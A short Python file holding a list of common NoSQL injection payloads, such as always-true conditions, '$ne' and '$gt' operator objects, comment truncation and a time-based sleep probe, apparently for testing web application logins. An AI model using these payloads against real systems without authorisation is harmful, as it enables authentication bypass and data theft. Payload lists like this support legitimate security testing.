# payloads.py
# Common NoSQL injection payloads for web applications

NOSQLI_PAYLOADS = [
    "' OR '1'='1",
    "\" OR \"1\"=\"1",
    "{ \"$ne\": null }",
    "admin' --",
    "admin\" --",
    "admin' || '1'=='1",
    "admin\" || \"1\"==\"1",
    "anything' || 1==1 //",
    "anything\" || 1==1 //",
    "admin' && '1'=='1",
    "admin\" && \"1\"==\"1",
    "1' OR sleep(5000) && 'a'=='a",
    "1\" OR sleep(5000) && \"a\"==\"a",
    "{ $gt: \"\" }",
    "' }",
    "\" }",
]